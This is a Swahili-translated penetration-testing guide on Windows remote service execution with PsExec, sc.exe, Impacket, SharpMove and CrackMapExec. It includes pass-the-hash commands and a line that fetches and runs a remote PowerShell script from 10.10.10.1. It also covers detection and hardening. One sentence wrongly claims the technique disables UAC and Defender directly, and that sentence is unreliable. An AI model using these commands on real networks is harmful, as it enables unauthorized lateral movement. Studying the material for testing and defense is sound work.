# <span class="translation-source-anchor" id="remote-service-execution-psexec-winexec-scexec-smbexec-scmexec"></span>Utekelezaji wa Huduma za Mbali (PsExec, WinExec, ScExec, SMBExec, SCMExec)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-do-they-work"></span>Hufanya kazi vipi

Mbinu hizi hutumia vibaya Kidhibiti cha Huduma za Windows (SCM) kwa mbali kupitia SMB/RPC ili kutekeleza amri kwenye kompyuta lengwa. Itifaki ya Mbali ya Kidhibiti cha Huduma (SCMR) ni kiolesura kinachotumia RPC kwa ajili ya kusanidi na kudhibiti huduma za Windows kwenye kompyuta ya mbali. Kwa ruhusa za kutosha, mtumiaji anaweza kuunda au kusanidi upya huduma ambayo njia yake ya binary ina amri, kisha kuanzisha huduma hiyo ili kuitekeleza kwa mbali.<sup>[[5]](#references)</sup> Mtiririko wa kawaida ni:

1. Thibitisha utambulisho kwenye lengwa kupitia SMB/RPC (TCP/445); fikia ushiriki wa ADMIN$ wakati aina iliyochaguliwa inahitaji kuweka faili kwa muda au kupata matokeo hapo.
2. Nakili faili ya kutekelezeka au bainisha mstari wa amri wa LOLBAS ambao huduma itatekeleza.
3. Unda huduma kwa mbali kupitia SCM (MS-SCMR kupitia \PIPE\svcctl) inayoelekeza kwenye amri au binary hiyo.
4. Anzisha huduma ili kutekeleza payload na, kwa hiari, kunasa stdin/stdout kupitia bomba lenye jina.
5. Simamisha huduma na usafishe (futa huduma na binary zozote zilizowekwa).

Requirements/prereqs:
- Msimamizi wa Ndani kwenye lengwa (SeCreateServicePrivilege) au ruhusa za wazi za kuunda huduma kwenye lengwa.
- SMB (445) inaweza kufikiwa na Usimamizi wa Huduma za Mbali umeruhusiwa kupitia ngome ya kompyuta; ADMIN$ lazima ipatikane kwa aina zinazoitumia kuweka faili kwa muda au kupata matokeo.
- Vizuizi vya Mbali vya UAC: kwa akaunti za ndani, uchujaji wa tokeni unaweza kuzuia haki za msimamizi kupitia mtandao isipokuwa utumie akaunti ya Msimamizi iliyojengewa ndani au LocalAccountTokenFilterPolicy=1.
- Kerberos dhidi ya NTLM: kutumia jina la kompyuta/FQDN huwezesha Kerberos; kuunganisha kwa kutumia IP mara nyingi hurudi kwenye NTLM (na huenda kukazuiwa katika mazingira yaliyofanyiwa uimarishaji wa usalama).

Ikiwa hakuna akaunti ya huduma iliyobainishwa, `CreateService` hutumia `LocalSystem`, ambayo ina haki nyingi za ndani. Hii inaeleza athari kubwa ya utekelezaji wa SCM uliofanikiwa. Huzima UAC au Microsoft Defender moja kwa moja; mpigaji bado anahitaji haki za SCM za mbali, na vidhibiti vya vituo vya mwisho vinaweza kukagua au kuzuia huduma au payload.<sup>[[7]](#references)</sup><sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="manual-scexecwinexec-via-scexe"></span>ScExec/WinExec kwa mikono kupitia sc.exe

Ifuatayo inaonyesha mbinu ya msingi ya kuunda huduma. Picha ya huduma inaweza kuwa EXE iliyowekwa au LOLBAS kama cmd.exe au powershell.exe.

```cmd
:: Execute a one-liner without dropping a binary
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc

:: Drop a payload to ADMIN$ and execute it (example path)
copy payload.exe \\TARGET\ADMIN$\Temp\payload.exe
sc.exe \\TARGET create HTSvc binPath= "C:\\Windows\\Temp\\payload.exe" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc
```

Notes:
- Tarajia hitilafu ya muda kuisha unapoanzisha EXE isiyo ya huduma; utekelezaji bado hutokea.
- Ili kuwa rafiki zaidi kwa OPSEC, pendelea amri zisizo na faili (cmd /c, powershell -enc) au ufute mabaki yaliyowekwa.

Pata hatua za kina zaidi katika: https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="tooling-and-examples"></span>Zana na mifano

### <span class="translation-source-anchor" id="sysinternals-psexecexe"></span>PsExec.exe ya Sysinternals

- Zana la kawaida la usimamizi linalotumia SMB kuweka PSEXESVC.exe kwenye ADMIN$, kusakinisha huduma ya muda (jina chaguomsingi PSEXESVC), na kuelekeza I/O kupitia mabomba yenye majina.
- Mifano ya matumizi:<sup>[[1]](#references)</sup>

```cmd
:: Interactive SYSTEM shell on remote host
PsExec64.exe -accepteula \\HOST -s -i cmd.exe

:: Run a command as a specific domain user
PsExec64.exe -accepteula \\HOST -u DOMAIN\user -p 'Passw0rd!' cmd.exe /c whoami /all

:: Customize the service name for OPSEC (-r)
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

- Unaweza kuizindua moja kwa moja kutoka Sysinternals Live kupitia WebDAV:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

OPSEC
- Huacha matukio ya kusakinisha/kuondoa huduma (jina la huduma mara nyingi ni PSEXESVC isipokuwa -r itumike) na huunda C:\Windows\PSEXESVC.exe wakati wa utekelezaji.

### <span class="translation-source-anchor" id="impacket-psexecpy-psexec-like"></span>Impacket psexec.py (inayofanana na PsExec)

- Hutumia huduma iliyopachikwa inayofanana na RemCom. Huweka faili ya muda ya huduma (mara nyingi ikiwa na jina la nasibu) kupitia ADMIN$, huunda huduma (chaguomsingi mara nyingi ni RemComSvc), na kuelekeza I/O kupitia bomba lenye jina.

```bash
# Password auth
psexec.py DOMAIN/user:Password@HOST cmd.exe

# Pass-the-Hash
psexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST cmd.exe

# Kerberos (use tickets in KRB5CCNAME)
psexec.py -k -no-pass -dc-ip 10.0.0.10 DOMAIN/user@host.domain.local cmd.exe

# Change service name and output encoding
psexec.py -service-name HTSvc -codec utf-8 DOMAIN/user:Password@HOST powershell -nop -w hidden -c "iwr http://10.10.10.1/a.ps1|iex"
```

Kwenye Kali, mifano ya Impacket inaweza kupatikana kwenye `/usr/share/doc/python3-impacket/examples/`. Ikiwa hakuna nenosiri lililotolewa, zana itaomba moja. `-k` ya Impacket huomba uthibitishaji wa Kerberos badala ya NTLM, kwa kawaida kwa kutumia akiba ya sasa ya vitambulisho au vitambulisho vilivyotolewa.

```bash
#If no password is provided, it will be prompted
./psexec.py [[domain/]username[:password]@]<targetName or address>
./psexec.py -hashes <LM:NT> administrator@10.10.10.103 #Pass-the-Hash
psexec \\192.168.122.66 -u Administrator -p 123456Ww
psexec \\192.168.122.66 -u Administrator -p '<password>' # Sysinternals PsExec password authentication
```

Mabaki
- Faili ya muda ya EXE kwenye C:\Windows\ (herufi 8 za nasibu). Jina la huduma ni RemComSvc kwa chaguomsingi, isipokuwa libadilishwe.

### Impacket smbexec.py (SMBExec)

- Huunda huduma ya muda inayozindua cmd.exe na kutumia bomba lenye jina kwa I/O. Kwa kawaida huepuka kuweka malipo kamili ya EXE; utekelezaji wa amri huwa wa mwingiliano kwa kiasi.

```bash
smbexec.py DOMAIN/user:Password@HOST
smbexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral na SharpMove

- [SharpLateral](https://github.com/mertdas/SharpLateral) (C#) hutekeleza mbinu kadhaa za kusogea kati ya mifumo, zikiwemo utekelezaji unaotegemea huduma.

```cmd
SharpLateral.exe redexec HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe.exe malware.exe ServiceName
```

- [SharpMove](https://github.com/0xthirteen/SharpMove) hutumia SCM na mifumo mingine kadhaa ya Windows kutekeleza kwa mbali kwa uthibitishaji, ikiwemo kurekebisha/kuunda huduma.

```cmd
SharpMove.exe action=modsvc computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true servicename=TestService
SharpMove.exe action=startservice computername=remote.host.local servicename=TestService
```

- Unaweza pia kutumia CrackMapExec kutekeleza kupitia mifumo tofauti ya nyuma (psexec/smbexec/wmiexec):

```bash
cme smb HOST -u USER -p PASS -x "whoami" --exec-method psexec
cme smb HOST -u USER -H NTHASH -x "ipconfig /all" --exec-method smbexec
```

#### <span class="translation-source-anchor" id="scmexec-with-sharpmove"></span>SCMExec kwa kutumia SharpMove

Kitendo cha SCM huunda huduma inayoitwa `WindowsDebug` na kuielekeza kwenye malipo ambayo tayari yapo kwenye seva pangishi ya mbali.<sup>[[6]](#references)</sup>

```powershell
SharpMove.exe action=scm computername=remote.host.local command="C:\windows\temp\payload.exe" servicename=WindowsDebug amsi=true
```

## <span class="translation-source-anchor" id="opsec-detection-and-artifacts"></span>OPSEC, ugunduzi na mabaki

Mabaki ya kawaida kwenye seva pangishi/mtandao unapotumia mbinu zinazofanana na PsExec:
- Matukio ya Usalama 4624 (Aina ya Kuingia 3) na 4672 (Haki Maalum) kwenye lengwa kwa akaunti ya msimamizi iliyotumika.
- Matukio ya Usalama 5140/5145 ya Kushiriki Faili na Maelezo ya Kina ya Kushiriki Faili yanayoonyesha ufikiaji wa ADMIN$ na uundaji/uandikaji wa faili za huduma (kwa mfano, PSEXESVC.exe au faili ya .exe yenye herufi 8 za nasibu).
- **Mfumo** 7045 kutoka kwa Kidhibiti Huduma kwa ajili ya kusakinisha huduma kwenye lengwa: majina kama PSEXESVC, RemComSvc, au jina maalum (`-r` / `-service-name`). Hii inathibitisha kuwa huduma ilisakinishwa, si kwamba faili yake ya programu ilitekelezwa. Linganisheni muhuri wake wa muda na njia ya picha na matukio ya michakato au ingizo linalolingana la kupata mapema picha ya huduma, linapopatikana.<sup>[[4]](#references)</sup>
- Sysmon 1 (Uundaji wa Mchakato) kwa services.exe au picha ya huduma, 3 (Muunganisho wa Mtandao), 11 (Uundaji wa Faili) katika C:\Windows\, 17/18 (Bomba Limeundwa/Limeunganishwa) kwa mabomba kama vile \\.\pipe\psexesvc, \\.\pipe\remcom_*, au majina yanayobadilika nasibu.
- Kipengee cha usajili kwa EULA ya Sysinternals: HKCU\Software\Sysinternals\PsExec\EulaAccepted=0x1 kwenye mashine ya mwendeshaji (ikiwa halijazimwa).

Mawazo ya kutafuta vitisho
- Toa tahadhari kuhusu usakinishaji wa huduma ambapo ImagePath ina cmd.exe /c, powershell.exe, au maeneo ya TEMP.
- Tafuta uundaji wa michakato ambapo ParentImage ni C:\Windows\PSEXESVC.exe au michakato tanzu ya services.exe inayoendeshwa kama LOCAL SYSTEM na kutekeleza shell.
- Weka alama kwa mabomba yenye majina yanayoishia na -stdin/-stdout/-stderr au majina ya mabomba yanayotambulika ya nakala za PsExec.

## <span class="translation-source-anchor" id="troubleshooting-common-failures"></span>Utatuzi wa matatizo ya hitilafu za kawaida
- Ufikiaji umekataliwa (5) wakati wa kuunda huduma: akaunti si msimamizi wa ndani kwa kweli, vizuizi vya mbali vya UAC kwa akaunti za ndani, au ulinzi wa EDR dhidi ya kuchezea njia ya jozi ya huduma.
- `The network path was not found (53)` au haikuweza kuunganishwa na ADMIN$: ngome inazuia SMB/RPC au ushiriki wa msimamizi umezimwa.
- Kerberos inashindwa lakini NTLM imezuiwa: unganisha kwa kutumia jina la seva/FQDN (si anwani ya IP), hakikisha SPN ziko sahihi, au tumia -k/-no-pass pamoja na tiketi unapotumia Impacket.
- Huduma inaisha muda wa kusubiri wakati wa kuanza lakini mzigo wa programu umeendeshwa: hili linatarajiwa ikiwa si faili halisi ya jozi ya huduma; hifadhi matokeo kwenye faili au tumia smbexec kwa I/O ya moja kwa moja.

## <span class="translation-source-anchor" id="hardening-notes"></span>Vidokezo vya kuimarisha usalama
- Windows 11 24H2 na Windows Server 2025 zinahitaji sahihi ya SMB kwa chaguomsingi kwa miunganisho inayotoka (na miunganisho inayoingia kwenye Windows 11). Hili halizuii matumizi halali ya PsExec yenye vitambulisho halali, lakini huzuia matumizi mabaya ya uhamishaji wa SMB usio na sahihi na huenda likaathiri vifaa visivyotumia sahihi.<sup>[[2]](#references)</sup>
- Uzuiaji mpya wa NTLM wa kiteja cha SMB (Windows 11 24H2/Server 2025) unaweza kuzuia kurejelea NTLM wakati wa kuunganisha kwa anwani ya IP au kwenye seva zisizo za Kerberos. Katika mazingira yaliyoimarishwa kiusalama, hili litavuruga PsExec/SMBExec zinazotumia NTLM; tumia Kerberos (jina la seva/FQDN) au sanidi vighairi iwapo vinahitajika kihalali.<sup>[[2]](#references)</sup>
- Kanuni ya ruhusa za chini kabisa: punguza uanachama wa wasimamizi wa ndani, pendelea ruhusa za msimamizi za Just-in-Time/Just-Enough, tekeleza LAPS, na fuatilia/toa tahadhari kuhusu usakinishaji wa huduma wa tukio 7045.

## <span class="translation-source-anchor" id="see-also"></span>Tazama pia

- Utekelezaji wa mbali unaotumia WMI (mara nyingi bila faili):

{{#ref}}
./wmiexec.md
{{#endref}}

- Utekelezaji wa mbali unaotumia WinRM:

{{#ref}}
./winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [PsExec - Sysinternals | Microsoft Learn](https://learn.microsoft.com/sysinternals/downloads/psexec)
- [2] [Uimarishaji wa usalama wa SMB katika Windows Server 2025 na Windows 11](https://techcommunity.microsoft.com/blog/filecab/smb-security-hardening-in-windows-server-2025--windows-11/4226591)
- [3] [Kutumia Vitambulisho Kumiliki Kompyuta za Windows - Sehemu ya 2 (PSExec na Huduma)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/)
- [4] [Microsoft – Kutatua tatizo la kuwasha upya bila kutarajiwa kwa kutumia kumbukumbu za matukio ya mfumo](https://learn.microsoft.com/en-us/troubleshoot/windows-server/performance/troubleshoot-unexpected-reboots-system-event-logs)
- [5] [Vipimo Vilivyo Wazi vya Microsoft - Muhtasari wa Itifaki ya Mbali ya Kidhibiti cha Huduma](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/d5bd5712-fa64-44bf-9433-3651f6a5ce97)
- [6] [GitHub – SharpMove](https://github.com/0xthirteen/SharpMove)
- [7] [Microsoft Learn – akaunti ya LocalSystem](https://learn.microsoft.com/en-us/windows/win32/services/localsystem-account)
- [8] [Microsoft Learn – kitendakazi cha `CreateService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)

{{#include ../../banners/hacktricks-training.md}}
